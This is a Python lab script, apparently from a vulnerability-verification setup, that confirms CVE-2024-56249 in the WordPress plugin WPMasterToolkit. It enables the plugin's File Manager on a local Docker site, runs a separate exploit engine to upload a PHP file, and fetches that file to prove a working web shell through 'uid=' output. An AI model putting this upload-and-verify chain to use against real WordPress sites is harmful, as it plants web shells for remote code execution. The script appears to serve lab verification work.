#!/usr/bin/env python3
"""CVE-2024-56249 — verifikasi penuh: aktifkan modul File Manager, jalankan engine,
lalu GET shell yang benar-benar ada di disk."""
import os, re, sys, json, time, shutil, subprocess, urllib.request, urllib.parse, http.cookiejar
sys.path.insert(0, "/home/fayrieren/0xfay-lab-verified/work/labs")
from verify_cve import up, seed, down, ACTIVE

CVE, SLUG = "CVE-2024-56249", "wpmastertoolkit"
d = f"/home/fayrieren/0xfay-lab-verified/work/labs/plugins/{CVE}"
subs = [os.path.join(d, x) for x in os.listdir(d) if os.path.isdir(os.path.join(d, x))]
root = subs[0] if subs else d
shutil.rmtree(ACTIVE, ignore_errors=True); os.makedirs(ACTIVE)
shutil.copytree(root, os.path.join(ACTIVE, "plugin"))
ok, err = up(8095, SLUG)
if not ok: print("COMPOSE_FAIL", err); down(); sys.exit(1)
time.sleep(14); print("seed:", seed(8095, SLUG)[-100:])

php = """<?php
require '/var/www/html/wp-load.php';
$o = get_option('wpmastertoolkit_settings', array());
$o['WPMastertoolkit_File_Manager'] = '1';
update_option('wpmastertoolkit_settings', $o);
echo "ENABLED";
"""
r = subprocess.run(["sudo","-A","docker","compose","exec","-T","wp","sh","-c",
                    "cat > /tmp/en.php && cd /var/www/html && php /tmp/en.php"],
                   env=dict(os.environ,SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass"),
                   cwd=ACTIVE, input=php, capture_output=True, text=True, timeout=90)
print("enable:", r.stdout.strip()[:60])

# run engine with correct filepath (current month) and filename
fp = "wp-content/uploads/2026/12"
pr = subprocess.run([sys.executable, f"/home/fayrieren/{CVE}/engine_orig.py",
                     "-u", "http://127.0.0.1:8095", "-un", "admin", "-p", "adminpass",
                     "-fp", fp, "-fn", "labtest.php"],
                    capture_output=True, text=True, timeout=280, cwd=f"/home/fayrieren/{CVE}")
print("ENGINE:", (pr.stdout or "")[-600:])
print("ERR:", (pr.stderr or "")[-200:])

disk = subprocess.run(["sudo","-A","docker","compose","exec","-T","wp","sh","-c",
                       "find /var/www/html/wp-content/uploads -name '*.php' -newermt '-15 minutes' 2>/dev/null"],
                      env=dict(os.environ,SUDO_ASKPASS="/home/fayrieren/.config/sudo-askpass"),
                      cwd=ACTIVE, capture_output=True, text=True, timeout=60)
files = [l.strip() for l in (disk.stdout or "").splitlines() if l.strip()]
print("FILES:", files)
for fp_ in files:
    webp = fp_.replace("/var/www/html","")
    try:
        b = urllib.request.urlopen(f"http://127.0.0.1:8095{webp}", timeout=8).read().decode("utf-8","replace")
        m = re.search(r"uid=\d+\([^)]+\)", b)
        if m: print("PROOF:", json.dumps({"path":webp,"uid":m.group(0)})); break
        else: print("NO_UID at", webp, "| head:", b[:100])
    except Exception as e: print("ERR", webp, e)
down()